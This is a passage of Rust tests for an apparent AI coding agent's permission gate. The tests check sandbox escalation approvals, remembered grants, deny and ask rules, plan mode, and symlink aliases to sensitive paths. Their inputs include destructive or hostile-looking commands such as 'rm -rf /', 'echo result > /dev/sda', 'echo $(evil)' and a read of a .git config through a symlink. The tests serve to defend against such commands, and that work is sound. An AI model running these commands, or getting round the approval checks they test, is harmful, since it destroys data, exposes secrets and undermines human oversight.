                        "sandbox_escalate(make check *)",
                        &format!("sandbox_escalate_write({pattern})"),
                    ],
                    &[],
                    &[],
                ),
                approver.clone(),
            );
            for target in ["next.log", "logs/next.log"] {
                let inside = format!("make check > {}", directory.join(target).display());
                assert!(ok(&p, "bash", bash(&inside)).await, "{pattern}");
                assert!(p.sandbox_escalation_remembered(&inside), "{pattern}");
            }
            assert!(!ok(&p, "bash", bash(&command)).await, "{pattern}");
            assert!(!p.sandbox_escalation_remembered(&command), "{pattern}");
            assert_eq!(approver.ask_count(), 1);
            for tool in ["bash_write", "sandbox_escalate_write"] {
                let rule = parse_rule(&format!("{tool}({pattern})")).unwrap();
                let alias = PathFacts::gather_with_resolved(
                    &directory.join("alias/out.log"),
                    &directory,
                    Some(&outside),
                );
                assert!(
                    !rule.matches_shell_write(tool, &alias),
                    "{pattern}: canonical alias escaped cwd"
                );
            }
        }
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn log_wrappers_require_every_command_and_write_scope() {
        let command = bash("make check > /tmp/check.log 2>&1");
        for allow in [
            vec!["bash(make check *)"],
            vec!["bash_write(/tmp/**)", "bash_write(/private/tmp/**)"],
            vec!["bash"],
        ] {
            let approver = ScriptedApprover::new(vec![]);
            let p = gate(Mode::Manual, rules(&allow, &[], &[]), approver.clone());
            assert!(!ok(&p, "bash", command.clone()).await, "{allow:?}");
            assert_eq!(approver.ask_count(), 1);
        }
        let allow = [
            "bash(make check *)",
            "bash_write(/tmp/**)",
            "bash_write(/private/tmp/**)",
        ];
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Manual, rules(&allow, &[], &[]), approver.clone());
        assert!(ok(&p, "bash", command).await);
        assert!(
            !ok(
                &p,
                "bash",
                bash("make check > /tmp/check.log 2> /elsewhere/check.log")
            )
            .await
        );
        assert!(!p.sandbox_escalation_remembered("make check > /tmp/check.log"));
        let escalation = gate(
            Mode::Manual,
            rules(&["sandbox_escalate(make check *)"], &[], &[]),
            approver,
        );
        assert!(!escalation.sandbox_escalation_remembered("make check > /tmp/check.log"));
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn log_wrappers_session_cache_tracks_commands_and_directories() {
        let approver =
            ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::WorkspaceSession)]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(ok(&p, "bash", bash("make check > /tmp/check.log")).await);
        assert!(ok(&p, "bash", bash("make check jobs=2 > /tmp/next.log")).await);
        assert_eq!(approver.ask_count(), 1);
        assert!(!ok(&p, "bash", bash("make install > /tmp/next.log")).await);
        assert!(!ok(&p, "bash", bash("make check > /elsewhere/next.log")).await);
        assert!(
            !ok(
                &p.fresh_session(),
                "bash",
                bash("make check > /tmp/next.log")
            )
            .await
        );

        // Leaving the sandbox is remembered for the project only (plan 283).
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Project)]);
        let p = gate_with_writer(Mode::Manual, approver.clone(), ScriptedWriter::succeeding());
        assert_eq!(
            p.escalate_sandbox("make check > /tmp/check.log", None, 0)
                .await
                .outcome,
            EscalationOutcome::Approved(EscalationApproval::User)
        );
        assert!(p.sandbox_escalation_remembered("make check jobs=2 > /tmp/next.log"));
        assert!(!p.sandbox_escalation_remembered("make check > /elsewhere/next.log"));
        assert!(!p.sandbox_escalation_remembered("make install > /tmp/next.log"));
        assert!(
            p.fresh_session()
                .sandbox_escalation_remembered("make check > /tmp/next.log"),
            "a project rule outlives the session"
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn log_wrappers_respect_hard_gates_and_explicit_asks() {
        let allow = [
            "bash(make check *)",
            "bash_write(/tmp/**)",
            "bash_write(/private/tmp/**)",
        ];
        for deny in [
            "bash(make check *)",
            "bash_write(/tmp/**)",
            "bash_write(/private/tmp/**)",
        ] {
            let approver = ScriptedApprover::new(vec![]);
            let p = gate(Mode::Manual, rules(&allow, &[deny], &[]), approver.clone());
            // deny 同时检查原文与规范目标，分别验证两种路径拼写。
            let input = if deny.starts_with("bash_write") {
                bash(&format!(
                    "make check > {}/check.log",
                    if deny.contains("/private/") {
                        "/private/tmp"
                    } else {
                        "/tmp"
                    }
                ))
            } else {
                bash("make check > /tmp/check.log")
            };
            assert!(
                p.check_call("bash", &input, 0, true)
                    .await
                    .unwrap_err()
                    .contains("deny permission rule")
            );
            assert_eq!(approver.ask_count(), 0);
        }
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once); 2]);
        let p = gate(
            Mode::Manual,
            rules(
                &allow,
                &[],
                &["bash_write(/tmp/**)", "bash_write(/private/tmp/**)"],
            ),
            approver.clone(),
        );
        for _ in 0..2 {
            assert!(
                p.check_call("bash", &bash("make check > /tmp/check.log"), 0, true)
                    .await
                    .is_ok()
            );
        }
        assert_eq!(approver.ask_count(), 2);
        assert!(
            approver
                .asked()
                .iter()
                .all(|req| req.remember_rules.is_none())
        );

        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Plan, rules(&allow, &[], &[]), approver.clone());
        let input = bash("echo done > /tmp/check.log");
        assert!(
            p.check_call("bash", &input, 0, true)
                .await
                .unwrap_err()
                .contains("plan mode")
        );
        assert!(!crate::tools::Builtin::Bash.concurrency_safe(&input));
        assert!(crate::tools::Builtin::Bash.concurrency_safe(&bash("echo \"EXIT:$?\"")));
        assert_eq!(approver.ask_count(), 0);

        let approver = ScriptedApprover::new(vec![]);
        let p = gate(
            Mode::Manual,
            rules(&["bash", "bash_write(/**)"], &[], &[]),
            approver.clone(),
        );
        assert!(!ok(&p, "bash", bash("rm -rf build > /tmp/check.log")).await);
        assert!(approver.asked()[0].description.contains("[destructive]"));
        assert!(!ok(&p, "bash", bash("echo result > /dev/sda")).await);
        assert!(
            approver.asked()[1]
                .description
                .contains("[sensitive redirect path]")
        );
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn log_wrappers_match_canonical_write_targets_and_keep_sensitive_reads_blocked() {
        let root =
            std::env::temp_dir().join(crate::resource_id::fresh("kloop-log-scopes-").unwrap());
        let logs = root.join("logs");
        let outside = root.join("outside");
        let sensitive = root.join(".git");
        for dir in [&logs, &outside, &sensitive] {
            std::fs::create_dir_all(dir).unwrap();
        }
        std::os::unix::fs::symlink(&outside, logs.join("alias")).unwrap();
        std::os::unix::fs::symlink(&sensitive, logs.join("vcs")).unwrap();
        std::os::unix::fs::symlink(&sensitive, root.join("vcs-alias")).unwrap();
        let logs = std::fs::canonicalize(logs).unwrap();
        let allow = vec![
            "bash(make check *)".to_string(),
            format!("bash_write({}/**)", logs.display()),
        ];
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(
            Mode::Manual,
            PermissionRules {
                allow: allow.clone(),
                ..Default::default()
            },
            approver.clone(),
        );
        assert!(
            !ok(
                &p,
                "bash",
                bash(&format!("make check > {}/alias/out.log", logs.display()))
            )
            .await
        );
        assert!(approver.asked()[0].remember_rules.is_some());
        for _ in 0..2 {
            assert!(
                !ok(
                    &p,
                    "bash",
                    bash(&format!("make check > {}/vcs/out.log", logs.display()))
                )
                .await
            );
        }
        assert!(
            approver.asked()[1..]
                .iter()
                .all(|req| req.remember_rules.is_none()
                    && req.description.contains("[sensitive redirect path]"))
        );
        let input = bash(&format!(
            "cat {} > {}/out.log",
            root.join("vcs-alias/config").display(),
            logs.display()
        ));
        assert!(
            p.check_call("bash", &input, 0, true)
                .await
                .unwrap_err()
                .contains("sensitive path")
        );
        assert_eq!(approver.ask_count(), 3);

        let denied = Permissions::new(
            Mode::Bypass,
            &PermissionRules {
                allow,
                deny: vec![format!("bash_write({}/**)", logs.display())],
                ask: vec![],
            },
            test_cwd(),
            None,
        )
        .unwrap();
        assert!(
            denied
                .check(
                    "bash",
                    &bash(&format!("make check > {}/alias/out.log", logs.display())),
                    0
                )
                .await
                .unwrap_err()
                .contains("deny permission rule")
        );
        std::fs::remove_dir_all(root).unwrap();
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn log_wrappers_do_not_turn_literal_directory_names_into_glob_grants() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
        let writer = ScriptedWriter::succeeding();
        let p = gate_with_writer(Mode::Manual, approver.clone(), writer.clone());
        assert!(ok(&p, "bash", bash("make check > '/tmp/log[123]/out.log'")).await);
        assert_eq!(
            approver.asked()[0].approval_scopes,
            vec![ApprovalScope::Once]
        );
        assert!(writer.calls.lock().unwrap().is_empty());
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn log_wrappers_preserve_leading_spaces_in_directory_rules() {
        let directory = crate::resource_id::fresh(" logs-").unwrap();
        let command = format!("make check > '{directory}/first.log'");
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Project)]);
        let writer = ScriptedWriter::succeeding();
        let p = gate_with_writer(Mode::Manual, approver, writer.clone());
        assert!(ok(&p, "bash", bash(&command)).await);
        let stored = writer.calls.lock().unwrap()[0].clone();
        assert_eq!(
            stored,
            vec![
                "bash(make check *)".to_string(),
                format!("bash_write({directory}/**)")
            ]
        );
        let restarted = gate(
            Mode::Manual,
            PermissionRules {
                allow: stored,
                ..Default::default()
            },
            ScriptedApprover::new(vec![]),
        );
        assert!(
            ok(
                &restarted,
                "bash",
                bash(&format!("make check > '{directory}/next.log'"))
            )
            .await
        );
        let escalation = gate(
            Mode::Manual,
            rules(
                &[
                    "sandbox_escalate(make check *)",
                    &format!("sandbox_escalate_write({directory}/**)"),
                ],
                &[],
                &[],
            ),
            ScriptedApprover::new(vec![]),
        );
        assert!(escalation.sandbox_escalation_remembered(&command));
    }

    /// An unparseable script is remember-able too, keyed on its own text: the
    /// identical command skips the second question, a different one still asks,
    /// and the durable scope is never offered — plan 145, the key is this run's
    /// own command text, so a stored copy could only ever match a byte-identical
    /// re-run. The gate here *has* a writable store, which is what makes the
    /// missing `Project` scope a statement rather than an accident.
    /// Plan 129 fixed this on the escalation door; the ordinary gate is the
    /// door the user actually met it at. The fixture writes a file on purpose:
    /// `2>&1` used to be enough to land here, and plan 144 took it back, so
    /// what is left on this path is a script that really does something the
    /// argv cannot show.
    #[tokio::test]
    async fn opaque_bash_is_remembered_verbatim_for_the_session() {
        let approver = ScriptedApprover::new(vec![
            Decision::Allow(ApprovalScope::WorkspaceSession),
            Decision::Allow(ApprovalScope::Once),
        ]);
        let writer = ScriptedWriter::succeeding();
        let p = gate_with_writer(Mode::Manual, approver.clone(), writer.clone());
        let script = "cd sub && go test ./pkg -run X > out.log";
        assert!(ok(&p, "bash", bash(script)).await);
        assert_eq!(
            approver.asked()[0].approval_scopes,
            vec![ApprovalScope::Once, ApprovalScope::WorkspaceSession],
            "a writable store is not enough: an opaque script has no durable scope"
        );
        assert_eq!(
            approver.asked()[0].remember_rules,
            Some(vec!["only this exact command text".to_string()]),
            "the prompt states the real granularity"
        );

        assert!(ok(&p, "bash", bash(script)).await);
        assert_eq!(approver.ask_count(), 1, "same text, not asked again");

        // A different opaque script still asks — the scripted Once is spent on
        // it, then the exhausted approver denies, which proves it asked.
        assert!(ok(&p, "bash", bash("cd sub && go test ./other > out.log")).await);
        assert!(!ok(&p, "bash", bash("cd sub && go test ./third > out.log")).await);
        assert_eq!(approver.ask_count(), 3);

        assert!(
            writer.calls.lock().unwrap().is_empty(),
            "nothing about an opaque script reaches the durable store"
        );
    }

    #[tokio::test]
    async fn file_write_remembers_parent_directory_scope() {
        let approver =
            ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::WorkspaceSession)]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(ok(&p, "write_file", file("/elsewhere/src/a.rs")).await);
        assert!(
            ok(&p, "write_file", file("/elsewhere/src/b.rs")).await,
            "same directory cached"
        );
        assert!(
            !ok(&p, "write_file", file("/elsewhere/src/deep/c.rs")).await,
            "subdirectory asks"
        );
        assert_eq!(approver.ask_count(), 2);
        assert_eq!(
            approver.asked()[0].remember_rules,
            Some(vec!["write_file(/elsewhere/src/**)".to_string()])
        );
    }

    // ── denial semantics & misc ─────────────────────────────────────────

    #[tokio::test]
    async fn user_denial_message_guides_the_model() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        let err = p
            .check("write_file", &file("/elsewhere/x.txt"), 0)
            .await
            .unwrap_err();
        assert!(err.contains("declined"), "{err}");
        assert!(err.contains("different approach"), "{err}");
    }

    /// Plan 216: inside a turn a No is its own refusal, which dispatch turns
    /// into the end of the turn; a caller outside any turn (`check_call`) has no
    /// turn to end and hears the ordinary denial. A plain Deny stays a denial on
    /// both paths.
    #[tokio::test]
    async fn a_stop_is_its_own_refusal_only_inside_a_turn() {
        let approver = ScriptedApprover::new(vec![Decision::Stop, Decision::Stop, Decision::Deny]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        let write = file("/elsewhere/x.txt");
        assert_eq!(
            p.check_call_with_resolved_path(
                "write_file",
                &write,
                None,
                None,
                0,
                Default::default(),
                None
            )
            .await,
            Err(Refusal::Stopped)
        );
        assert_eq!(
            p.check_call("write_file", &write, 0, false).await,
            Err(user_denial("write_file"))
        );
        assert_eq!(
            p.check_call_with_resolved_path(
                "write_file",
                &write,
                None,
                None,
                0,
                Default::default(),
                None
            )
            .await,
            Err(Refusal::Denied(user_denial("write_file")))
        );
        assert_eq!(approver.ask_count(), 3);
    }

    #[tokio::test]
    async fn no_approver_auto_denies_instead_of_hanging() {
        let p = Permissions::new(
            Mode::Manual,
            &rules(&[], &[], &[]),
            PathBuf::from("/work/proj"),
            None,
        )
        .unwrap();
        assert!(
            p.check("write_file", &file("/elsewhere/x"), 0)
                .await
                .is_err()
        );
        assert!(
            p.check("bash", &bash("ls"), 0).await.is_ok(),
            "read-only still passes"
        );
        assert!(
            p.check("write_file", &file("x"), 0).await.is_ok(),
            "a contained write needs no approver either"
        );
    }

    #[tokio::test]
    async fn description_carries_depth_hazard_and_detail() {
        let approver = ScriptedApprover::new(vec![Decision::Deny, Decision::Deny]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        let _ = p.check("bash", &bash("rm -rf x"), 1).await;
        let _ = p.check("write_file", &file("/elsewhere/a.txt"), 0).await;
        let asked = approver.asked();
        assert_eq!(
            asked[0].description,
            "[sub-agent] [destructive] bash: rm -rf x"
        );
        assert_eq!(asked[1].description, "write_file: /elsewhere/a.txt");
    }

    /// The approval request carries a file-change diff for edit/write so the
    /// human sees the change; other tools carry none. The kind travels with the
    /// text: a frontend must never have to infer "this is a diff".
    #[tokio::test]
    async fn confirm_request_carries_a_change_preview() {
        let approver = ScriptedApprover::new(vec![Decision::Deny, Decision::Deny, Decision::Deny]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        let _ = p
            .check(
                "edit_file",
                &json!({"path": "/elsewhere/f.rs", "old_string": "foo", "new_string": "bar"}),
                0,
            )
            .await;
        // A path that does not exist is previewed as a new file.
        let _ = p
            .check(
                "write_file",
                &json!({"path": "/work/proj/does-not-exist.txt", "content": "hi\n"}),
                0,
            )
            .await;
        let _ = p.check("bash", &bash("rm -rf x"), 0).await;
        let asked = approver.asked();
        // The file cannot be read here, so the edit degrades to a two-string diff.
        assert_eq!(
            asked[0].preview,
            Some(ConfirmPreview::FileChange("-1  foo\n+1  bar".into()))
        );
        assert_eq!(
            asked[1].preview,
            Some(ConfirmPreview::FileChange("(new file)\n+1  hi".into()))
        );
        assert_eq!(asked[2].preview, None, "non-file calls carry no preview");
    }

    /// The sandbox auto-allow layer: a contained call runs without asking —
    /// opaque scripts included, containment replaces analysis — while the
    /// identical un-contained call still asks.
    #[tokio::test]
    async fn sandbox_auto_allow_skips_asking_for_contained_calls_only() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        for cmd in ["echo x > f.txt", "cargo build", "echo $(evil)"] {
            assert!(
                p.check_call("bash", &bash(cmd), 0, /*sandbox_auto_allow*/ true)
                    .await
                    .is_ok(),
                "{cmd}"
            );
        }
        assert_eq!(approver.ask_count(), 0);

        // Same non-readonly call, not contained: reaches the ask layer
        // (empty script = deny).
        assert!(
            p.check_call(
                "bash",
                &bash("cargo build"),
                0,
                /*sandbox_auto_allow*/ false
            )
            .await
            .is_err()
        );
        assert_eq!(approver.ask_count(), 1);
    }

    /// Everything above the auto-allow layer keeps its say: deny rules
    /// reject outright, safety checks and explicit ask rules still go to
    /// the human (the ask-rule half is deliberately stricter than cc).
    #[tokio::test]
    async fn deny_safety_and_ask_rules_outrank_sandbox_auto_allow() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(
            Mode::Manual,
            rules(&[], &["bash(git push *)"], &[]),
            approver.clone(),
        );
        assert!(
            p.check_call("bash", &bash("git push origin"), 0, true)
                .await
                .is_err()
        );
        assert_eq!(approver.ask_count(), 0, "deny is a verdict, not a question");

        // 删的是工作区里的目录；只删临时目录的 `rm` 不算危险（plan 286）。
        let approver = ScriptedApprover::new(vec![Decision::Deny]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(
            p.check_call("bash", &bash("rm -rf build"), 0, true)
                .await
                .is_err()
        );
        assert!(approver.asked()[0].description.contains("[destructive]"));

        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
        let p = gate(
            Mode::Manual,
            rules(&[], &[], &["bash(cargo publish *)"]),
            approver.clone(),
        );
        assert!(
            p.check_call("bash", &bash("cargo publish --dry-run"), 0, true)
                .await
                .is_ok()
        );
        assert_eq!(
            approver.ask_count(),
            1,
            "ask rule asked despite the sandbox"
        );
    }

    /// The escalation consent step: approver decisions map to Approved/
    /// Declined, bypass auto-approves without asking, and no approver (or
    /// mock) reports NotAttempted so the caller falls back to the hint.
    #[tokio::test]
    async fn escalate_sandbox_maps_decision_and_mode() {
        let approver = ScriptedApprover::new(vec![
            Decision::Allow(ApprovalScope::Once),
            Decision::Deny,
            Decision::Stop,
        ]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert_eq!(
            p.escalate_sandbox("npm install", None, 0).await.outcome,
            EscalationOutcome::Approved(EscalationApproval::User)
        );
        assert_eq!(
            p.escalate_sandbox("git push", None, 0).await.outcome,
            EscalationOutcome::Declined
        );
        assert_eq!(
            p.escalate_sandbox("git push", None, 0).await.outcome,
            EscalationOutcome::Stopped
        );
        assert_eq!(approver.ask_count(), 3);
        assert!(approver.asked()[0].description.contains(
            "[sandbox denied — run outside the sandbox, with full access?] bash: npm install"
        ));

        // Bypass (--permission-mode bypass): escalate without asking.
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Bypass, rules(&[], &[], &[]), approver.clone());
        assert_eq!(
            p.escalate_sandbox("curl x", None, 0).await.outcome,
            EscalationOutcome::Approved(EscalationApproval::Bypass)
        );
        assert_eq!(approver.ask_count(), 0, "bypass does not prompt");

        // allow_all (tests / --mock): never auto-escalate.
        assert_eq!(
            Permissions::allow_all()
                .escalate_sandbox("rm x", None, 0)
                .await
                .outcome,
            EscalationOutcome::NotAttempted
        );

        // No approver available: NotAttempted, so the caller keeps the hint.
        let p = Permissions::new(
            Mode::Manual,
            &PermissionRules::default(),
            PathBuf::from("/"),
            None,
        )
        .unwrap();
        assert_eq!(
            p.escalate_sandbox("touch x", None, 0).await.outcome,
            EscalationOutcome::NotAttempted
        );
        p.set_mode(Mode::Bypass);
        assert_eq!(
            p.escalate_sandbox("touch x", None, 0).await.outcome,
            EscalationOutcome::Approved(EscalationApproval::Bypass)
        );
    }

    /// The escalation ask is remember-able like any other: answering with the
    /// project scope records `sandbox_escalate(...)` and the next command with
    /// that prefix escalates without a second prompt. This is the whole point —
    /// one real session asked about the same `go test` over and over. Only the
    /// project scope exists for it (plan 283).
    #[tokio::test]
    async fn a_remembered_escalation_is_not_asked_again() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Project)]);
        let p = gate_with_writer(Mode::Manual, approver.clone(), ScriptedWriter::succeeding());

        assert_eq!(
            p.escalate_sandbox("go test ./pkg -run X", None, 0)
                .await
                .outcome,
            EscalationOutcome::Approved(EscalationApproval::User)
        );
        assert_eq!(approver.ask_count(), 1);
        assert_eq!(
            approver.asked()[0].remember_rules,
            Some(vec!["sandbox_escalate(go test *)".to_string()]),
            "the offered rule is escalation-specific, not bash(...)"
        );
        assert_eq!(
            approver.asked()[0].approval_scopes,
            vec![ApprovalScope::Once, ApprovalScope::Project]
        );

        // Same two-word prefix, different arguments: covered, no second ask.
        assert_eq!(
            p.escalate_sandbox("go test ./other", None, 0).await.outcome,
            EscalationOutcome::Approved(EscalationApproval::Remembered)
        );
        assert_eq!(approver.ask_count(), 1, "remembered, so not asked again");

        // A different command is still asked about (the scripted approver is
        // exhausted, so a prompt would deny — which is what proves it asked).
        assert_eq!(
            p.escalate_sandbox("cargo build", None, 0).await.outcome,
            EscalationOutcome::Declined
        );
        assert_eq!(approver.ask_count(), 2);
    }

    /// A fresh session keeps the approver and the mode but none of what the old
    /// session remembered; plan mode falls back to the mode it was entered from.
    #[tokio::test]
    async fn a_fresh_session_forgets_session_approvals_and_leaves_plan_mode() {
        let approver =
            ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::WorkspaceSession)]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(ok(&p, "bash", bash("go test ./pkg")).await);
        assert!(ok(&p, "bash", bash("go test ./other")).await);
        assert_eq!(approver.ask_count(), 1, "remembered for the session");
        p.set_mode(Mode::Bypass);
        assert!(p.enter_plan());

        let fresh = p.fresh_session();
        assert_eq!(fresh.mode(), Mode::Bypass);
        // The old gate is untouched: the new session did not reach into it.
        assert_eq!(p.mode(), Mode::Plan);
        p.set_mode(Mode::Manual);
        assert!(ok(&p, "bash", bash("go test ./third")).await);
        assert_eq!(approver.ask_count(), 1);
        // Same approver: back in manual, the fresh gate asks it (and, the
        // script exhausted, gets a no).
        fresh.set_mode(Mode::Manual);
        assert!(!ok(&fresh, "bash", bash("go test ./other")).await);
        assert_eq!(approver.ask_count(), 2);
    }

    /// An opaque script cannot be keyed on, so leaving the sandbox for it is
    /// asked once each time (plan 283): the session-wide wildcard it used to
    /// offer was bypass for the rest of the session, and the probe scripts it
    /// was for now get the network as a capability instead.
    #[tokio::test]
    async fn an_opaque_command_is_only_allowed_once() {
        let approver = ScriptedApprover::new(vec![
            Decision::Allow(ApprovalScope::WorkspaceSession),
            Decision::Allow(ApprovalScope::Once),
        ]);
        let p = gate_with_writer(Mode::Manual, approver.clone(), ScriptedWriter::succeeding());
        let opaque = "tmp=$(mktemp -d) && git archive HEAD | tar -x -C \"$tmp\"";
        assert_eq!(
            p.escalate_sandbox(opaque, None, 0).await.outcome,
            EscalationOutcome::Declined,
            "a scope that was not offered is no answer"
        );
        assert_eq!(
            p.escalate_sandbox(opaque, None, 0).await.outcome,
            EscalationOutcome::Approved(EscalationApproval::User)
        );
        for request in approver.asked() {
            assert_eq!(request.approval_scopes, vec![ApprovalScope::Once]);
            assert_eq!(request.remember_rules, None);
        }
        assert_eq!(
            p.escalate_sandbox("x=$(date) && echo $x", None, 0)
                .await
                .outcome,
            EscalationOutcome::Declined,
            "nothing was remembered; the exhausted approver says no"
        );
        assert_eq!(approver.ask_count(), 3);
    }

    /// What the sandbox refused rides the prompt. Without it the notice tells
    /// the reader only that the sandbox blocked something, which is the one
    /// thing they already knew — and a blocked socket and a blocked write are
    /// answered with completely different knobs.
    #[tokio::test]
    async fn the_escalation_prompt_says_what_was_blocked() {
        let approver = ScriptedApprover::new(vec![Decision::Deny]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        let denial = crate::sandbox::SandboxDenial {
            kind: crate::sandbox::DenialKind::Network,
            evidence: "listen tcp6 [::1]:0: bind: operation not permitted".to_string(),
            writes: Vec::new(),
        };
        p.escalate_sandbox("go test ./pkg", Some(&denial), 0).await;
        let notice = approver.asked()[0]
            .notice
            .clone()
            .expect("the escalation ask carries a notice");
        assert!(notice.contains("(network)"), "{notice}");
        assert!(
            notice.contains("listen tcp6 [::1]:0: bind: operation not permitted"),
            "{notice}"
        );
    }

    #[tokio::test]
    async fn allow_all_skips_every_layer() {
        let p = Permissions::allow_all();
        assert!(p.check("bash", &bash("rm -rf /"), 0).await.is_ok());
        assert!(
            p.check("write_file", &file(".git/hooks/x"), 0)
                .await
                .is_ok()
        );
    }

    // ── plan mode ───────────────────────────────────────────────────────

    /// Plan mode passes read-only exploration and refuses every mutating call
    /// outright — without consulting the approver (the point of the mode).
    /// exit_plan_mode is read-only here, so it is not blocked.
    #[tokio::test]
    async fn plan_mode_allows_reads_and_blocks_mutations() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Plan, rules(&[], &[], &[]), approver.clone());
        // Reads and read-only bash pass.
        assert!(ok(&p, "read_file", json!({"path": "x"})).await);
        assert!(ok(&p, "grep", json!({"pattern": "fn"})).await);
        assert!(ok(&p, "glob", json!({"pattern": "**/*.rs"})).await);
        assert!(ok(&p, "bash", bash("git status && ls")).await);
        assert!(ok(&p, "run_agent", json!({"prompt": "look around"})).await);
        assert!(ok(&p, "todo_write", json!({"todos": []})).await);
        assert!(ok(&p, "memory", json!({"action": "list"})).await);
        assert!(
            ok(
                &p,
                "memory",
                json!({"action": "read", "name": "preference"})
            )
            .await
        );
        assert!(ok(&p, "exit_plan_mode", json!({"plan": "do X"})).await);
        // Writes and side-effecting bash are refused.
        for (name, input) in [
            ("write_file", file("src/main.rs")),
            (
                "edit_file",
                json!({"path": "a.rs", "old_string": "a", "new_string": "b"}),
            ),
            ("bash", bash("echo hi > f.txt")),
            ("bash", bash("cargo build")),
            // Unknown tree options may take an operand and swallow `--`,
            // exposing `-o` as a write; the read-only classifier must not
            // vouch for them.
            ("bash", bash("tree --compress -- -o out.txt .")),
            (
                "memory",
                json!({"action": "write", "name": "x", "description": "d", "type": "user", "content": "c"}),
            ),
            ("memory", json!({"action": "delete", "name": "x"})),
        ] {
            let err = p.check(name, &input, 0).await.unwrap_err();
            assert!(err.contains("plan mode"), "{name}: {err}");
        }
        assert_eq!(approver.ask_count(), 0, "plan mode never asks");
    }

    /// Memory writes are durable private state, not an approval decision. The
    /// scheduler-layer auto-allow keeps the user out of the prompt loop while
    /// plan mode (above it) still refuses them.
    #[tokio::test]
    async fn manual_mode_auto_allows_memory_mutations_without_asking() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(
            ok(
                &p,
                "memory",
                json!({"action": "write", "name": "x", "description": "d", "type": "user", "content": "c"})
            )
            .await
        );
        assert!(ok(&p, "memory", json!({"action": "delete", "name": "x"})).await);
        assert_eq!(approver.ask_count(), 0);
    }

    #[tokio::test]
    async fn plan308_bash_has_no_approval_or_grant_fallback() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(
            Mode::Plan,
            rules(&[], &[], &["bash(git status)"]),
            approver.clone(),
        );
        for (command, reason) in [
            ("go env GOROOT", "cannot run in a read-only sandbox"),
            ("git status", "plan mode"),
        ] {
            let error = p.check("bash", &bash(command), 0).await.unwrap_err();
            assert!(error.contains(reason), "{error}");
        }
        let input = json!({"command": "ls", "background": true});
        assert!(
            p.check("bash", &input, 0)
                .await
                .unwrap_err()
                .contains("plan mode")
        );
        assert_eq!(approver.ask_count(), 0);
    }

    #[cfg(target_os = "macos")]
    #[tokio::test]
    async fn plan308_sandbox_verdict_ignores_project_and_session_grants() {
        // The gate now asks the host whether seatbelt can be applied; force the
        // yes path so this stays a verdict test, not a sandbox test.
        let _applicable = crate::sandbox::SeatbeltApplicableForTest::set(true);
        let fixture = tempfile::tempdir().unwrap();
        let root = fixture.path().canonicalize().unwrap();
        let write = format!("sandbox_write({})", root.display());
        let approver = ScriptedApprover::new(vec![]);
        let p = Permissions::new(
            Mode::Manual,
            &rules(&["sandbox_escalate(touch *)", &write], &[], &[]),
            root.clone(),
            Some(approver.clone()),
        )
        .unwrap();
        p.remember_in_session([SESSION_NETWORK_SIGNATURE.into()]);
        let policy = crate::sandbox::SandboxPolicy::workspace(&root, &[], false);
        let execution = crate::sandbox::ExecutionContext::sandboxed(Some(&policy));
        let normal = p
            .check_call_with_execution("bash", &bash("go env GOROOT"), 0, execution, None)
            .await
            .unwrap();
        assert_eq!(
            normal.grants,
            SandboxGrants {
                network: true,
                writable: vec![root]
            }
        );
        assert!(p.sandbox_escalation_remembered("touch marker"));
        p.enter_plan();
        for command in ["go env GOROOT", "touch marker", "ls", "ls 2>/dev/null"] {
            let outcome = p
                .gate_call("bash", &bash(command), None, None, 0, execution, None)
                .await;
            assert_eq!(
                outcome.result.unwrap(),
                Verdict {
                    sandbox: SandboxPlan::PlanReadOnly,
                    ..Verdict::default()
                },
                "{command}"
            );
            assert!(outcome.approvals.is_empty(), "{command}");
        }
        assert_eq!(approver.ask_count(), 0);
    }

    /// When the workspace configures a sandbox but Seatbelt cannot be applied,
    /// Plan Bash must fail closed rather than silently running `git status` or
    /// other statically read-only commands without isolation (plan 308).
    #[cfg(target_os = "macos")]
    #[tokio::test]
    async fn plan308_unapplicable_configured_seatbelt_refuses_without_degrading() {
        let _applicable = crate::sandbox::SeatbeltApplicableForTest::set(false);
        let fixture = tempfile::tempdir().unwrap();
        let root = fixture.path().canonicalize().unwrap();
        let approver = ScriptedApprover::new(vec![]);
        let p = Permissions::new(
            Mode::Manual,
            &rules(&[], &[], &[]),
            root.clone(),
            Some(approver.clone()),
        )
        .unwrap();
        let policy = crate::sandbox::SandboxPolicy::workspace(&root, &[], false);
        let execution = crate::sandbox::ExecutionContext::sandboxed(Some(&policy));
